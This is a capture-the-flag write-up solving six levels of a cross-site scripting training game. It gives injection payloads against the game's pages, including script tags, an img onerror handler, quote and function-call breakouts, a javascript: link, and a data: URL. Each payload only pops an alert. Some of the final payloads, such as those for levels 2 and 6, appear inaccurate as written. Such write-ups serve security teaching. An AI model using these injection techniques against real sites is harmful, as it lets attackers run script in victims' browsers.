# Solutions to xss-game.appspot.com

# Introduction
This repository is used to present solutions for the XSS challenge at https://xss-game.appspot.com/.

----

## Level 1: Hello, world of XSS
As the first challenge, it demonstrates a common cause of cross-site scripting, where user input is directly included in the page without proper sanitization. Some initial tests that can be performed include `<i>test</i>` too see if the application correctly santize this output. It does not, since the test text turns italic, indicating that HTML tags are being processed.

Since HTML injection is possible, we can attempt to inject a script tag that triggers an alert: `<script>alert(1)</script>`.

The full payload to solve the challenge:

`https://xss-game.appspot.com/level1/frame1.jpg?query=<script>alert(1)</script>`

----

## Level 2: Persistence is key
The important observation is that the forum process inputs in the message field of the forum. We can see an image referenced like:
```src="/static/level2_icon.png"``` in the page source. 
Trying the same test as `<i>test</i>` yields similar results as in level 1, but it does not pop up an alert when issuing `<script>alert(1)</script>`.

The key part here is that we can input ```<img src=x onerror=alert(1)/>``` to reference a picture that does not exist on the page and trigger an alert when the page gets rendered. This exploits the onerror event handler, which executes JavaScript when an image fails to load.

The full payload to solve the challenge:

```
https://xss-game.appspot.com/level2/frame<img src=x onerror=alert(1)/>
```

----

## Level 3: That sinking feeling
First attempt is to test a random input after the `#` symbol, like ```https://xss-game.appspot.com/level3/frame#test```. We observe
that we get Image "NaN". This is a good sign that the application navigates to non-pictures.

While investigating the functions in the source code; the following two snippets are of interest.
First, the below code snippet sets the new images using jquery. It sets the current tabcontent to the current htmlfile and then later load it in using ```onload()```.

```html
    var html = "Image " + parseInt(num) + "<br>";
        html += "<img src='/static/level3/cloud" + num + ".jpg' />";
        $('#tabContent').html(html);
```

The num object is in our crosshair because if we can escape the `src` string, we can inject something else when the page gets rendered.

Note that `self.location.hash.substring(1)` will remove any hashsymbol before the number.

```javascript
window.onload = function() { 
// Extra code so that we can communicate with the parent page
      window.addEventListener("message", function(event){
        if (event.source == parent) {
          chooseTab(unescape(self.location.hash.substr(1)));
        }
      }, 
```

`window.onload`  is an event handler in JavaScript that gets triggered when the entire page (including all
dependent resources such as stylesheets and images) has loaded.

`window.onload = function() { setInputFieldReturnHandler(); }`

Basically, we have to escape the current `src` attribute with a single quote `'` that identifies the termination of the src attribute value, and then inject our payload using  `onerror=alert(1)`

The full payload to solve the challenge:

`https://xss-game.appspot.com/level3/frame#3'onerror='alert(1)'"`

----

## Level 4: Context matters

For this level, we have the ability to enter input. As an initial step, we can enter some test input in the timer search bar. By entering the string value "test", we observe two things:
1. The page displays: "Your timer will execute in test seconds".
2. The HTML source shows: `onload="startTimer('test');"`.

Reflected XSS is therefore possible here.

For further exploitation, we tried to input a script tag in an attempt to interpret the response `<script>alert(1)</script>`. The response code from this is:

```html  
<!doctype html>
<html>
  <head>
    <!-- Internal game scripts/styles, mostly boring stuff -->
    <script src="/static/game-frame.js"></script>
    <link rel="stylesheet" href="/static/game-frame-styles.css" />

    <script>
      function startTimer(seconds) {
        seconds = parseInt(seconds) || 3;
        setTimeout(function() { 
          window.confirm("Time is up!");
          window.history.back();
        }, seconds * 1000);
      }
    </script>
  </head>
  <body id="level4">
    <img src="/static/logos/level4.png" />
    <br>
    <img src="/static/loading.gif" onload="startTimer('&lt;script&gt;alert(1)&lt;/script&gt;');" />
    <br>
    <div id="message">Your timer will execute in &lt;script&gt;alert(1)&lt;/script&gt; seconds.</div>
  </body>
</html>
```  

This shows that the input was properly sanitized, as we can see in the message field: `<div id="message">Your timer will execute in &lt;script&gt;alert(1)&lt;/script&gt; seconds.</div>`

However, we can still exploit this vulnerability. The issue lies in the JavaScript context where our input is placed within the `startTimer` function call:
`<img src="/static/loading.gif" onload="startTimer('&lt;script&gt;alert(1)&lt;/script&gt;');" />` We tried `); alert(1)` to break out of the function context, but we need to be more careful about the syntax.

We have to modify our script to fit the current context. By using the payload `');alert(1)//`, we can:
1. Close the original function call with `');`.
2. Execute our alert with `alert(1)`.
3. Comment out the rest of the line with `//`.

The full payload to solve the challenge:

`https://xss-game.appspot.com/level4/frame?timer=');alert(1)//`


## Level 5: Breaking protocol

For this level, we also have the ability to enter input. As an initial step, we can test ```<script>alert(1)</script>``` in the email field to see if it's possible to execute scripts directly. This gives us the following:
```html
<!doctype html>
<html>
  <head>
    <!-- Internal game scripts/styles, mostly boring stuff -->
    <script src="/static/game-frame.js"></script>
    <link rel="stylesheet" href="/static/game-frame-styles.css" />
  </head>

  <body id="level5">
    <img src="/static/logos/level5.png" /><br><br>
    <!-- We're ignoring the email, but the poor user will never know! -->
    Enter email: <input id="reader-email" name="email" value="">

    <br><br>
    <a href="&lt;script&gt;alert(1)&lt;/script&gt;">Next >></a>
  </body>
</html>
We can see that the script is being properly encoded into HTML entity equivalents:
<a href="&lt;script&gt;alert(1)&lt;/script&gt;">Next >></a>
```

```
< becomes &lt;
> becomes &gt;
' becomes &#39;
" becomes &quot;
```

Hence, it's not possible to execute scripts directly in the input field. However, the `next` parameter is interesting, and we proceed to analyze that parameter. This gives us https://xss-game.appspot.com/level5/frame/signup?next=confirm.
If we navigate to https://xss-game.appspot.com/level5/frame/signup?next=test, we see that the href attribute changes to `<a href="test">Next >></a>`. So, we have identified two potential vulnerabilities here:

1. It's possible to redirect the user to a potentially malicious site by changing the next value to a different domain.
2. We can use the javascript: URI scheme with `next=javascript:alert()` to execute JavaScript when the link is clicked.

To make this attack work, we need to social engineer a user into clicking the "Next" button, which will then execute our JavaScript payload.
URI schemes: https://en.wikipedia.org/wiki/List_of_URI_schemes

The full payload to solve the challenge:

`https://xss-game.appspot.com/level5/frame/signup?next=javascript:alert()`

----

## Level 6: Follow the 🐇

In this challenge, we learn that JavaScript libraries can be loaded based on URL parameters or the `location.hash` value. By entering `#data`, we can see that the page displays `"Loaded gadget from data"`. 
So it is possible to include data directly within the URL.

Technical breakdown:

- Fragment Identifier (`#`): This part of the URL is used to direct the browser to a specific part of a webpage. It's usually used for internal navigation within the page.
- Data URL Scheme `(data:text/plain,...)`: The data: scheme allows embedding data directly within the URL. The `text/plain` specifies the MIME type, and the comma separates the MIME type from the actual data.
- `alert(1)` is the JavaScript payload that will be executed when the data URL is processed by the application.

The full payload to solve the challenge:

`https://xss-game.appspot.com/level6/frame#data:text/'test',alert(1)`

